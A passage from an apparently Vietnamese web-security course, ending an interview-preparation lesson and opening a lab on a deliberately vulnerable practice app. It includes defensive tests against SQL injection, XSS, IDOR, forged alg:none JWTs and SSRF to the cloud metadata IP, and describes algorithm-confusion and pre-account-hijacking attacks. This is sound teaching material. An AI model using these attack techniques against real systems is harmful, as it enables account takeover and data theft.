  assert.equal(ch.status, 200);
  const res = await fetch(&#96;&#36;{base}/api/me&#96;, { headers: { Authorization: &#96;Bearer &#36;{oldTok}&#96; } });
  assert.equal(res.status, 401);
});

test('INT-07: OAuth merge onto unverified account wipes pre-registered attacker password', async () =&gt; {
  await fetch(&#96;&#36;{base}/auth/oauth-merge&#96;, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ email: 'pre@fpt.edu.vn' }),
  });
  const login = await fetch(&#96;&#36;{base}/auth/login&#96;, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ email: 'pre@fpt.edu.vn', password: 'EvilPass!99' }),
  });
  assert.equal(login.status, 401);
});</code></pre>

<p>Chạy <code>node --test --test-reporter=spec chay/sec-10-4-phong-van/04-interview-defense-tests.mjs</code>:</p>
<div class="out">✔ INT-01: Parameterized query blocks UNION SQL injection (17.846791ms)
✔ INT-02: Reflected XSS is HTML-escaped and paired with CSP header (1.967333ms)
✔ INT-03: IDOR blocked when u-an requests u-binh invoice inv-2 (3.230375ms)
✔ INT-04: Forged JWT with alg:none is rejected with 401 (2.456083ms)
✔ INT-05: SSRF to cloud metadata IP 169.254.169.254 is blocked with 400 (4.190416ms)
✔ INT-06: Password change bumps roleVersion and revokes old JWT immediately (42.248458ms)
✔ INT-07: OAuth merge onto unverified account wipes pre-registered attacker password (5.167625ms)
ℹ tests 7
ℹ suites 0
ℹ pass 7
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 226.778084</div>

<p>Mỗi khi phỏng vấn viên đưa cho bạn một đoạn mã lạ hoặc một sơ đồ kiến trúc trên bảng trắng, hãy lướt mắt theo đúng <strong>6 điểm kiểm tra nhẩm trong phỏng vấn</strong> theo thứ tự để không bao giờ sót lỗ hổng ẩn:</p>

<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Xác thực &amp; vệ sinh Token (AuthN)</div><div class="lz-nsub">Route đã buộc đăng nhập chưa? Thuật toán JWT có bị ghim chặt, chữ ký so bằng thời gian hằng số và phiên/<code>roleVersion</code> có thu hồi được không?</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Phân quyền từng bản ghi (IDOR &amp; RBAC)</div><div class="lz-nsub">Câu truy vấn có khoá theo <code>owner_id = req.user.id</code> hay kiểm vai trò rõ ràng ở server không — tuyệt đối không tin <code>userId</code> hay <code>role</code> từ client?</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Ranh giới Đầu vào &amp; Đầu ra (SQLi / XSS / Mass Assignment)</div><div class="lz-nsub">SQL đã tham số hoá chưa, HTML đã thoát ký tự kèm CSP chưa, và body JSON có lọc theo danh sách trắng thay vì trải thẳng không?</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Phòng thủ phía Trình duyệt (Cookie, CSRF &amp; CORS)</div><div class="lz-nsub">Cookie đã bật đủ <code>HttpOnly; Secure; SameSite=Lax</code> chưa? Tuyến đổi dữ liệu dùng cookie đã chống CSRF chưa? CORS đã giới hạn origin rõ ràng chưa?</div></div></div>
<div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">Gọi ra ngoài, Tải tệp &amp; Bí mật</div><div class="lz-nsub">URL gọi ra ngoài đã qua danh sách trắng (SSRF) chưa, tệp tải lên có chuẩn hoá kiểu và kiểm chủ không, bí mật có nằm ngoài Git và gói frontend không?</div></div></div>
<div class="lz-node"><span class="lz-badge">6</span><div class="lz-nbody"><div class="lz-ntitle">Nhánh lỗi, Log &amp; Test hồi quy</div><div class="lz-nsub">Mã có đóng an toàn khi gặp lỗi (fail closed), tránh ghi log token/mật khẩu, và khoá bản vá bằng test tự động chưa?</div></div></div>
</div>

<h3>7. Câu trả lời yếu hoặc vá nhầm vs. câu trả lời ghi điểm tuyệt đối</h3>
<p>Rất nhiều ứng viên trượt vòng bảo mật không phải vì không biết gì, mà vì lặp lại những cách "vá nửa vời" quen miệng. Hãy đối chiếu câu trả lời yếu bên trái với câu trả lời ghi điểm bên phải:</p>

<table>
<thead>
<tr><th>Câu trả lời yếu / vá nhầm (cờ đỏ hay gặp)</th><th>Vì sao phỏng vấn viên bắt bẻ</th><th>Câu trả lời mạnh (tư duy kỹ sư thực chiến)</th></tr>
</thead>
<tbody>
<tr><td>"Để chống SQL injection, em dùng regex xoá dấu nháy đơn và các từ như <code>SELECT</code>, <code>DROP</code>."</td><td>Dễ bị vượt qua ở cột số, mẹo hoa/thường/comment hay mã hoá; lại làm hỏng dữ liệu thật như tên <code>O'Brien</code>.</td><td>"Dùng truy vấn tham số hoá / prepared statement (hoặc hàm ORM an toàn) để cấu trúc SQL và dữ liệu không bao giờ trộn lẫn."</td></tr>
<tr><td>"Để chống IDOR, em đổi ID số tăng dần sang UUID ngẫu nhiên."</td><td>UUID chỉ là che giấu (obfuscation), không phải phân quyền — hễ lộ qua log, email hay link chia sẻ là ai cũng mở được.</td><td>"Bắt buộc kiểm quyền sở hữu từng bản ghi ở server (<code>WHERE id = ? AND owner_id = req.user.id</code>); UUID chỉ là lớp phụ."</td></tr>
<tr><td>"Em băm mật khẩu bằng SHA-256 trước khi lưu CSDL."</td><td>SHA-256 được thiết kế để chạy cực nhanh; GPU hiện đại dò hàng tỷ chuỗi băm nhanh mỗi giây.</td><td>"Dùng hàm băm mật khẩu chậm, có cost factor kèm salt ngẫu nhiên riêng cho mỗi user: ưu tiên <code>Argon2id</code> hoặc <code>scrypt</code> (tốn bộ nhớ — memory-hard); <code>bcrypt</code> (cost &ge; 12) là lựa chọn chấp nhận được và hay gặp."</td></tr>
<tr><td>"Em lưu JWT trong <code>localStorage</code>, đăng xuất thì xoá đi là xong."</td><td>Chỉ cần một lỗi XSS là lấy sạch <code>localStorage</code>, và xoá ở client không hề vô hiệu hoá bản JWT đã bị đánh cắp.</td><td>"Ưu tiên cookie <code>HttpOnly; Secure; SameSite=Lax</code> kèm chống CSRF, access token sống ngắn, refresh token thu hồi được và kiểm <code>roleVersion</code>."</td></tr>
<tr><td>"Bật CORS sẽ chặn hacker gọi vào backend API của em."</td><td>CORS chỉ là luật của trình duyệt; <code>curl</code> và script bỏ qua hoàn toàn.</td><td>"CORS chỉ kiểm soát trang web khác nguồn nào được đọc phản hồi trên trình duyệt; kiểm quyền gọi API phải làm bằng AuthN/AuthZ ở server."</td></tr>
<tr><td>"Em lỡ push tệp <code>.env</code> lên GitHub nên chạy <code>git revert</code> là an toàn."</td><td>Bí mật vẫn nằm nguyên trong lịch sử commit Git và bot quét repo công khai lấy gần như ngay lập tức.</td><td>"Xoay vòng/thu hồi mọi khoá bị lộ đầu tiên, kiểm audit log, rồi mới dọn lịch sử và gắn <code>gitleaks</code> vào CI."</td></tr>
<tr><td>"Bên React em đã ẩn nút Xoá với người dùng thường rồi."</td><td>Ai cũng gửi thẳng <code>DELETE /api/posts/12</code> bằng DevTools hoặc <code>curl</code> trong 2 giây.</td><td>"Ẩn nút chỉ là trải nghiệm UI; bắt buộc kiểm RBAC và chủ sở hữu ở route backend và tầng CSDL."</td></tr>
</tbody>
</table>

<h3>8. Bên Spring Boot / Java phỏng vấn hỏi gì? — và các câu xoáy nâng cao</h3>
<p>Nếu bạn đi phỏng vấn vị trí backend Java / <strong>Spring Boot 3 + Spring Security 6</strong> (<a href="/courses/spring-boot">khoá Spring Boot</a>), phỏng vấn viên vẫn hỏi đúng những nguyên lý bảo mật trên nhưng quy sang công cụ của Spring. Giải thích nhanh 3 annotation/khái niệm Java trong đoạn mã dưới: <code>@Configuration</code> đánh dấu lớp cấu hình đăng ký các bean cho Spring; <code>@EnableMethodSecurity</code> bật tính năng kiểm quyền ngay trên từng phương thức như <code>@PreAuthorize</code>; còn <code>SecurityFilterChain</code> định nghĩa chuỗi bộ lọc bảo mật HTTP (CORS, CSRF, header và luật phân quyền tuyến) cho mọi request đi vào.</p>
<p><em>(Đoạn mã Java dưới đây dùng để minh hoạ — không chạy trong môi trường Node.js của bài — thể hiện đúng các cấu hình chuẩn Spring Security 6 mà phỏng vấn viên hay hỏi về API phi trạng thái, băm mật khẩu, header và phân quyền phương thức.)</em></p>

<pre><code class="language-java"><span class="tok-comment">// src/main/java/com/labshop/security/SecurityInterviewConfig.java</span>
package com.labshop.security;

import org.springframework.context.annotation.Bean;
import org.springframework.context.annotation.Configuration;
import org.springframework.security.config.Customizer;
import org.springframework.security.config.annotation.method.configuration.EnableMethodSecurity;
import org.springframework.security.config.annotation.web.builders.HttpSecurity;
import org.springframework.security.config.http.SessionCreationPolicy;
import org.springframework.security.crypto.bcrypt.BCryptPasswordEncoder;
import org.springframework.security.crypto.password.PasswordEncoder;
import org.springframework.security.web.SecurityFilterChain;

@Configuration
@EnableMethodSecurity
public class SecurityInterviewConfig {

  @Bean
  public PasswordEncoder passwordEncoder() {
    <span class="tok-comment">// Băm mật khẩu chậm kèm salt (Spring Security 6 cũng hỗ trợ sẵn Argon2PasswordEncoder)</span>
    return new BCryptPasswordEncoder(12);
  }

  @Bean
  public SecurityFilterChain securityFilterChain(HttpSecurity http) throws Exception {
    return http
        <span class="tok-comment">// CHỈ tắt CSRF cho API phi trạng thái dùng Bearer token; PHẢI giữ CSRF nếu xác thực bằng cookie!</span>
        .csrf(csrf -&gt; csrf.disable())
        .sessionManagement(sm -&gt; sm.sessionCreationPolicy(SessionCreationPolicy.STATELESS))
        .headers(headers -&gt; headers
            .contentSecurityPolicy(csp -&gt; csp.policyDirectives("default-src 'self'"))
            .frameOptions(frame -&gt; frame.deny()))
        .authorizeHttpRequests(auth -&gt; auth
            .requestMatchers("/api/health", "/auth/login").permitAll()
            .requestMatchers("/api/admin/**").hasRole("ADMIN")
            .anyRequest().authenticated())
        .oauth2ResourceServer(oauth2 -&gt; oauth2.jwt(Customizer.withDefaults()))
        .build();
  }
}</code></pre>

<p><strong>Ba câu hỏi bảo mật đặc trưng cho Spring Boot cần nhớ kỹ:</strong> (1) <em>"Khi nào được phép gọi <code>csrf.disable()</code>?"</em> — Chỉ khi API dùng header không tự gửi như <code>Authorization: Bearer</code>; nếu lưu JWT hoặc session ID trong cookie thì bắt buộc giữ CSRF! (2) <em>"Spring Data JPA có còn bị SQL/JPQL injection không?"</em> — Tham số đặt tên (<code>@Query("SELECT u FROM User u WHERE u.email = :email")</code>) là an toàn, nhưng nối chuỗi dữ liệu người dùng vào <code>EntityManager.createQuery("... " + input)</code> hoặc native query vẫn mở lại lỗ hổng injection. (3) <em>"Chặn IDOR trong Spring thế nào?"</em> — Khoá ngay ở repository bằng <code>findByIdAndOwnerId(id, jwt.getSubject())</code> hoặc kiểm chủ sở hữu qua <code>@PreAuthorize</code>.</p>

<p><strong>Ba câu xoáy nâng cao phỏng vấn viên hay dùng để đo độ chín của ứng viên:</strong></p>
<ol>
<li><strong>Đánh tráo thuật toán JWT (Algorithm confusion — <code>RS256</code> &rarr; <code>HS256</code>):</strong> Nếu server dùng cặp khoá bất đối xứng RSA (<code>RS256</code> — ký bằng khoá bí mật, kiểm bằng khoá công khai), một bộ kiểm lỗi tin vào header <code>alg</code> của token có thể bị lừa coi khoá công khai RSA làm khoá đối xứng HMAC-SHA256! <em>Cách vá:</em> luôn ghim cứng danh sách thuật toán cho phép trong hàm xác minh JWT (<code>algorithms: ['RS256']</code>) và không bao giờ tin <code>header.alg</code>.</li>
<li><strong>Tấn công kênh kề thời gian (Timing side-channel attack) khi so sánh chuỗi bí mật:</strong> So hai chuỗi bí mật bằng <code>token === expected</code> dừng ngay tại ký tự đầu tiên khác nhau, rò rỉ chênh lệch thời gian cực nhỏ mà kẻ tấn công đo thống kê qua nhiều request có thể khai thác. <em>Cách vá:</em> so hai buffer cùng độ dài bằng <code>crypto.timingSafeEqual</code> (Node) hoặc <code>MessageDigest.isEqual</code> (Java).</li>
<li><strong>Lỗ hổng bậc hai (Second-order / stored vulnerabilities):</strong> Dữ liệu vào được lưu an toàn vào PostgreSQL hôm nay, nhưng ngày mai bị ghép vào lệnh xuất CSV cho admin, cron xoá tệp hay báo cáo SQL thô. Luôn coi các cột CSDL vốn do người dùng nhập vào là dữ liệu chưa tin cậy ngay tại đích sử dụng chúng (<a href="/courses/web-security/learn?lessonSlug=sec-10-3-ra-soat">Bài 10.3</a>).</li>
</ol>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — nói liều/bịa khi không nhớ chính xác một mã CVE, cú pháp header hay chi tiết mật mã.</strong> Trong phỏng vấn bảo mật, tự tin bịa ra một cách phòng thủ sai (như nói "băm MD5 hai vòng là đủ an toàn" hay "HTTPS chặn được CSRF") là cờ đỏ nặng hơn rất nhiều so với việc thẳng thắn nhận mình chưa chắc. Phỏng vấn viên có kinh nghiệm rất tôn trọng câu trả lời trung thực, có cấu trúc: nêu nguyên lý rủi ro cốt lõi bạn nắm rõ, nói thẳng chi tiết bạn sẽ tra lại ở OWASP Cheat Sheets trước khi đưa lên production, và trình bày cách bạn viết test kiểm chứng cục bộ.</p></div>

<h3>Ở công ty làm thế nào</h3>
<p>Khi quản lý kỹ thuật và kỹ sư senior phỏng vấn thực tập sinh OJT hay lập trình viên junior, họ không đòi bạn phải là chuyên gia pentest toàn thời gian — họ chấm tư duy làm sản phẩm an toàn:</p>
<ul>
<li><strong>Mức đạt chắc suất (chuẩn OJT / Junior):</strong> Giải thích rõ ràng SQLi, XSS, IDOR, băm mật khẩu và giữ bí mật ngoài Git; tránh các cờ đỏ lớn (không đề xuất lưu mật khẩu thô, không chỉ kiểm ở client, không bỏ quên auth trên API); trình bày bình tĩnh theo từng ý gọn (như khung R-E-F-T).</li>
<li><strong>Điều giúp bạn vượt hẳn mặt bằng ứng viên:</strong> Nhắc tự nhiên bản cập nhật OWASP Top 10:2025, phát hiện được lỗi logic nghiệp vụ hoặc lỗi thu hồi phiên trong vòng live code review, nối lý thuyết với một lỗi thật bạn tự tái hiện và vá trong dự án (STAR-S), và có sẵn test hồi quy bảo mật (<code>node:test</code> / JUnit) trên GitHub (<a href="/courses/interview-prep">khoá IT Interview Prep</a>).</li>
<li><strong>Mẹo tiếng Anh cho buổi phỏng vấn kỹ thuật:</strong> Bạn không cần nói tiếng Anh hoa mỹ mới qua được vòng phỏng vấn tiếng Anh hoặc song ngữ (<a href="/courses/tieng-anh-ky-thuat-di-lam">khoá Technical English at Work</a>). Các câu ngắn gọn theo đúng cấu trúc Chủ ngữ – Động từ – Tân ngữ — <em>"The root cause is string concatenation. An attacker can dump the users table. We fix it with parameterized queries and a regression test."</em> — rõ ràng và thuyết phục hơn nhiều so với câu dài rối ngữ pháp.</li>
</ul>
<div class="callout warn"><strong>Tình huống mini — reviewer chặn một PR vì thiếu kiểm <code>owner_id</code> qua 5 bước:</strong>
<ol>
<li><strong>Mở PR:</strong> Một lập trình viên junior tạo PR thêm tuyến <code>GET /api/orders/:id</code> có gắn <code>authMiddleware</code> và câu lệnh <code>SELECT * FROM orders WHERE id = &#36;1</code>.</li>
<li><strong>Reviewer lần theo luồng dữ liệu:</strong> Kỹ sư senior lần theo <code>req.params.id</code> vào thẳng câu SQL và thấy <code>req.user.id</code> không hề được dùng để lọc chủ sở hữu (IDOR — A01:2025).</li>
<li><strong>Chặn PR (Request Changes):</strong> Reviewer để lại một bình luận ngắn gọn: <em>"User A đã đăng nhập có thể đổi <code>:id</code> để đọc đơn hàng của User B. Hãy thêm <code>AND owner_id = &#36;2</code> và viết một bài test âm (negative test)."</em></li>
<li><strong>Vá lỗi &amp; thêm test hồi quy:</strong> Tác giả sửa truy vấn thành <code>WHERE id = &#36;1 AND owner_id = &#36;2</code> (trả <code>404</code> nếu không khớp) và bổ sung ca <code>node:test</code> chứng minh User A gọi đơn của User B nhận <code>404</code>.</li>
<li><strong>CI xanh &amp; duyệt merge:</strong> Bộ test chạy xanh trên GitHub Actions, reviewer bấm Approve và bản vá lên nhánh chính an toàn — đúng thói quen làm việc thực tế mà nhà tuyển dụng tìm kiếm.</li>
</ol>
</div>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<ol>
<li><strong>"Toàn bộ web bên em đã chạy HTTPS (TLS). Như vậy HTTPS đã chặn sẵn SQL injection, XSS và CSRF rồi phải không?"</strong><br>
<em>Gợi ý trả lời gọn:</em> Không. HTTPS chỉ mã hoá dữ liệu trên đường truyền giữa trình duyệt và server, giúp chặn nghe lén và sửa gói tin trên mạng Wi-Fi (man-in-the-middle). Payload SQLi, mã XSS hay request CSRF giả mạo vẫn đi qua đường hầm HTTPS bình thường và được giải mã trọn vẹn tại server hoặc trình duyệt — mỗi loại đều cần lớp phòng thủ riêng ở tầng ứng dụng (truy vấn tham số hoá, thoát ký tự/CSP, và SameSite/token CSRF).</li>
<li><strong>"React tự động thoát ký tự trong biểu thức JSX như <code>{userInput}</code>. Vậy ứng dụng React/Next.js có miễn nhiễm với XSS không?"</strong><br>
<em>Gợi ý trả lời gọn:</em> Không. Cơ chế tự thoát ký tự của React bảo vệ các nút văn bản thông thường, nhưng XSS vẫn lọt qua <code>dangerouslySetInnerHTML</code>, liên kết <code>href="javascript:..."</code> chưa lọc giao thức, bộ hiển thị Markdown/HTML giàu chưa làm sạch, lỗi tuần tự hoá script khi SSR, hoặc tệp HTML/SVG độc tải lên cùng origin. Do đó vẫn phải làm sạch HTML giàu, kiểm giao thức URL, bật CSP và lưu token phiên trong cookie <code>HttpOnly</code>.</li>
<li><strong>"Giả sử ngay trong buổi phỏng vấn này anh hỏi một lỗ hổng hay một header bảo mật em chưa từng nghe tới. Em sẽ xử lý sao?"</strong><br>
<em>Gợi ý trả lời gọn:</em> Em sẽ không đoán bừa. Trước tiên em hỏi làm rõ ngữ cảnh và phân tích từ nguyên lý gốc (ranh giới tin cậy, mục tiêu kẻ tấn công, luồng dữ liệu). Sau đó em nói thẳng phần chi tiết mình cần kiểm lại trong OWASP Cheat Sheet Series hoặc tài liệu chính thức của framework, rồi mô tả cách tái hiện và khoá bằng test tự động trước khi merge.</li>
</ol>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok">
<ol>
<li>Chạy lần lượt cả 4 script demo phỏng vấn trên máy bạn: <code>node chay/sec-10-4-phong-van/01-live-coding-audit-vuln.mjs</code>, <code>node chay/sec-10-4-phong-van/02-live-coding-audit-fixed.mjs</code>, <code>node chay/sec-10-4-phong-van/03-auth-session-interview-lab.mjs</code> và <code>node --test --test-reporter=spec chay/sec-10-4-phong-van/04-interview-defense-tests.mjs</code>. Trước khi mở Demo 2, hãy tự nói thành tiếng cả 5 lỗ hổng trong Demo 1 theo khung R-E-F-T trong vòng dưới 3 phút.</li>
<li>Tạo một bản sao cục bộ của tệp <code>chay/sec-10-4-phong-van/04-interview-defense-tests.mjs</code> và viết thêm bài test thứ 8 <code>INT-08</code> để kiểm tra so sánh header nội bộ <code>X-Internal-Token</code> bằng <code>crypto.timingSafeEqual</code> hoặc kiểm tra JWT dùng thuật toán lạ như <code>HS512</code> bị trả về <code>401</code>.</li>
<li>Chọn một câu hỏi từ Ngân hàng A và một câu từ Ngân hàng B, bấm đồng hồ 60 giây trên điện thoại rồi nói thành tiếng câu trả lời R-E-F-T (một lượt tiếng Việt, một lượt bằng các câu tiếng Anh ngắn đơn giản). Ghi chú lại chỗ bạn bị khựng và rút gọn câu đó.</li>
<li>Viết một bản nháp 5 gạch đầu dòng theo công thức <strong>STAR-S</strong> (Situation, Threat, Action, Result, Safeguard) cho một lỗi bảo mật thật bạn từng sửa hoặc sẽ sửa trong dự án cá nhân/đồ án SWP391 để sẵn sàng đem vào buổi phỏng vấn OJT.</li>
</ol>
<p><strong>Đạt khi:</strong> Bộ test trong bản sao cục bộ của <code>04-interview-defense-tests.mjs</code> chạy xanh <code>8/8</code> ca, và bạn hoàn thành cả lượt luyện nói R-E-F-T trong 60 giây lẫn câu chuyện STAR-S 5 ý để bước sang bài Lab tổng hợp Chương 10 (<a href="/courses/web-security/learn?lessonSlug=sec-10-5-lab">Bài 10.5</a>).</p>
</div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
<div class="kv"><span class="k">R-E-F-T framework (khung trả lời 4 bước)</span><span class="v">Cấu trúc trả lời phỏng vấn bảo mật súc tích: Root cause (nguyên nhân gốc) &rarr; Exploit (khai thác) &rarr; Fix (vá tận gốc) &rarr; Test &amp; trade-off (kiểm chứng &amp; đánh đổi).</span></div>
<div class="kv"><span class="k">STAR-S storytelling (kể chuyện trải nghiệm có chốt phòng ngừa)</span><span class="v">Situation, Threat, Action, Result, Safeguard — khuôn kể lại một lỗi bảo mật thật bạn từng xử lý trong dự án.</span></div>
<div class="kv"><span class="k">JWT <code>alg: none</code> / algorithm confusion (đánh tráo thuật toán JWT)</span><span class="v">Lỗi xác minh token khi server tin header <code>alg</code> do client gửi, khiến kẻ xấu bỏ qua chữ ký hoặc giả mạo token.</span></div>
<div class="kv"><span class="k">Token / <code>roleVersion</code> revocation (thu hồi token theo số phiên bản)</span><span class="v">Gắn bộ đếm phiên bản vào JWT và đối chiếu với CSDL/Redis để đổi mật khẩu hay đăng xuất cưỡng bức vô hiệu hoá token cũ ngay lập tức.</span></div>
<div class="kv"><span class="k">Pre-account hijacking (chiếm tài khoản trước khi gộp OAuth)</span><span class="v">Lỗi khi kẻ xấu đăng ký trước tài khoản chưa xác thực bằng email nạn nhân rồi vẫn đăng nhập được sau khi nạn nhân gộp qua Google/OAuth.</span></div>
<div class="kv"><span class="k">Timing-safe comparison (so sánh thời gian hằng số)</span><span class="v">So sánh byte bằng <code>crypto.timingSafeEqual</code> để ngăn kẻ xấu dò chuỗi bí mật hoặc chữ ký HMAC qua thời gian phản hồi.</span></div>
<div class="kv"><span class="k">Fail closed (đóng an toàn khi gặp lỗi)</span><span class="v">Thiết kế nhánh xử lý ngoại lệ luôn từ chối truy cập mặc định khi xảy ra lỗi bất ngờ thay vì vô tình cho đi qua (OWASP A10:2025).</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
<li>Phỏng vấn viên chấm cách bạn phân tích ranh giới tin cậy, hậu quả thật, cách vá tận gốc và đánh đổi — hãy dùng khung <strong>R-E-F-T</strong> để giữ mọi câu trả lời dưới 60 giây và đi thẳng vào trọng tâm.</li>
<li>Nắm vững bản đồ <strong>OWASP Top 10:2025</strong> (đặc biệt SSRF gộp vào A01:2025, mục mới A03:2025 Lỗi chuỗi cung ứng và A10:2025 Xử lý ngoại lệ kém) và không bao giờ nhầm giữa XSS, CSRF và CORS.</li>
<li>Chống lưng cho câu trả lời bằng sự cố thật có nguồn (Equifax 2017, Capital One 2019, Log4Shell 2021, MOVEit 2023) và chuẩn bị sẵn một câu chuyện <strong>STAR-S</strong> từ chính dự án của bạn.</li>
<li>Khi gặp bài live-coding, lướt theo 6 điểm kiểm tra nhẩm: AuthN/JWT, phân quyền từng bản ghi (IDOR), SQL tham số hoá/thoát HTML, cờ cookie/CSRF/CORS, SSRF/tải tệp/bí mật, và nhánh lỗi/test hồi quy.</li>
<li>Tránh các kiểu "vá nửa vời" hay bị bắt bẻ: UUID không thay kiểm chủ sở hữu, xoá <code>localStorage</code> không thu hồi JWT bị cắp, CORS không chặn được <code>curl</code>, và <code>git revert</code> không cứu được tệp <code>.env</code> đã push công khai.</li>
<li>Tuyệt đối không bịa khi gặp chi tiết chưa biết — phân tích từ nguyên lý gốc, trung thực nêu chỗ cần tra cứu và luôn gắn giải pháp với bài test hồi quy tự động (<code>node:test</code> / Spring Security test).</li>
</ul>

<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-10-5-lab">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">Bài tiếp theo: 10.5 — Lab Chương 10 + Mốc dự án 10</span><span class="lc-sub">Kết hợp checklist, phân loại máy quét, rà soát mã nguồn và kỹ năng trả lời phỏng vấn trên một dự án hoàn chỉnh.</span></span>
</a>
<a class="link-card" href="/courses/interview-prep">
  <span class="lc-ico">💼</span>
  <span class="lc-body"><span class="lc-title">Khoá liên quan: IT Interview Prep</span><span class="lc-sub">Luyện trọn bộ vòng phỏng vấn backend, cách trình bày CV và giao tiếp kỹ thuật cho vị trí OJT và junior.</span></span>
</a>
<a class="link-card" href="/courses/authentication">
  <span class="lc-ico">🔐</span>
  <span class="lc-body"><span class="lc-title">Khoá liên quan: Authentication</span><span class="lc-sub">Đào sâu băm mật khẩu, phiên đăng nhập, xoay vòng JWT, OAuth 2.0, PKCE và passkey cho vòng hỏi xác thực.</span></span>
</a>
<a class="link-card" href="/courses/tieng-anh-ky-thuat-di-lam">
  <span class="lc-ico">🗣️</span>
  <span class="lc-body"><span class="lc-title">Khoá liên quan: Technical English at Work</span><span class="lc-sub">Rèn cách giải thích kiến trúc, review mã và bản vá bảo mật bằng các câu tiếng Anh ngắn gọn, rõ ý khi phỏng vấn.</span></span>
</a>
<a class="link-card" href="https://owasp.org/Top10/2025/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10:2025 — Tài liệu chuẩn chính thức</span><span class="lc-sub">Ôn nhanh đủ 10 nhóm rủi ro năm 2025 và đối chiếu với bản 2021 ngay trước buổi phỏng vấn kỹ thuật.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Nodejs_Security_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📘</span>
  <span class="lc-body"><span class="lc-title">OWASP Node.js Security Cheat Sheet</span><span class="lc-sub">Tài liệu tra cứu chính thức về các mẫu tăng cứng Node.js/Express thường xuất hiện trong phỏng vấn backend.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🍪</span>
  <span class="lc-body"><span class="lc-title">OWASP Session Management Cheat Sheet</span><span class="lc-sub">Hướng dẫn chuẩn về cờ cookie, thời hạn phiên, thu hồi token và các đánh đổi bảo mật đăng nhập/đăng xuất.</span></span>
</a>
</div>
`,
    },
    {
      title: "10.5 — 🧪 Lab 10: Pre-release security review & Project Milestone 10|||10.5 — 🧪 Lab chương 10: Rà soát bảo mật trước phát hành + 🛠 Mốc dự án 10",
      slug: "sec-10-5-lab",
      type: "EXERCISE",
      isFreePreview: true,
      description: "Thực hành tổng hợp trọn quy trình Chương 10 trên ứng dụng thử StudyMart (checklist 12 mục, lọc SARIF 2.1.0, rà soát luồng dữ liệu, vá tận gốc, khoá CI bằng node:test và bảo vệ theo R-E-F-T), kèm Mốc dự án 10.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 10 · Lesson 10.5 · Lab &amp; Course Project Milestone 10</span>
<h2>Run a full pre-release security review, fix every gap, and defend it like a team lead</h2>
<p class="lead">Reading checklists, scanners, code-review patterns, and interview frameworks in separate lessons is only half the skill. Real engineering teams combine all four in a single afternoon right before a release ships. In this lab, you take over a deliberately vulnerable Node.js + SQLite application (<strong>StudyMart</strong>) on <code>127.0.0.1</code>, run an executable 12-check audit, triage a multi-tool SARIF 2.1.0 report (catching an expired waiver and five scanner blind spots), hunt and fix every client-trust bug manually, lock your fixes with an 8-test <code>node:test</code> CI gate, defend your findings with <strong>R-E-F-T</strong> and <strong>STAR-S</strong>, and then apply the exact same workflow to your own course project for <strong>Milestone 10</strong>.</p>

<h3>1. Real-world scenario: StudyMart’s Friday pre-release security checkride</h3>
<p>Think of Chapter 10’s lab like a pilot’s <strong>pre-flight checkride</strong> before carrying passengers solo. In Lessons <a href="/courses/web-security/learn?lessonSlug=sec-10-1-checklist">10.1</a> through <a href="/courses/web-security/learn?lessonSlug=sec-10-4-phong-van">10.4</a>, you practised each instrument separately: running an executable security checklist, operating scanners (ZAP, Semgrep, CodeQL) and reading SARIF reports, tracing untrusted dataflows through a real codebase, and explaining root causes clearly under interview pressure. Today, the examiner puts you in the cockpit for the full sequence from start to finish.</p>
<p><strong>Your assignment:</strong> A small 3-person student team is about to deploy <strong>StudyMart</strong> — a mini study-materials and workshop handbook backend (Node.js + SQLite + Next.js frontend + Docker) — right before an SWP391 milestone demo or an OJT sprint review. You are the security reviewer on duty. The team ran automated scanners and generated a combined <strong>SARIF 2.1.0</strong> (Static Analysis Results Interchange Format — a standard JSON schema that unifies alerts from multiple scanners; <a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Lesson 10.2</a>) report, yet nobody has verified the repository config, checked whether temporary waivers expired, or manually traced business-logic routes. <strong>What if you hit “Deploy” after only skimming the scanner summary?</strong> You would ship a frontend webhook secret in the browser bundle, leave an expired CSP waiver silently ignored, allow negative-quantity orders, let one student steal another student’s receipts and uploaded files, and leave stolen JWTs alive after a password reset.</p>

<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Stage 1 · 10.1</span><span class="lz-t">Executable Checklist</span><span class="lz-d">Scan repo configs (<code>next.config.mjs</code>, <code>Dockerfile</code>, <code>NEXT_PUBLIC_*</code>) and probe live HTTP headers and CORS on <code>127.0.0.1</code>.</span></div>
<div class="lz-step"><span class="lz-k">Stage 2 · 10.2</span><span class="lz-t">SARIF 2.1.0 Triage</span><span class="lz-d">Separate True Positives from documented False Positives, catch expired waivers, and list False Negatives the scanners missed.</span></div>
<div class="lz-step"><span class="lz-k">Stage 3 · 10.3</span><span class="lz-t">Manual Codebase Audit</span><span class="lz-d">Trace <code>Source &rarr; Trust Boundary &rarr; Guard &rarr; Sink</code> to catch price tampering, IDOR, mass assignment, stale JWTs, and unsafe uploads.</span></div>
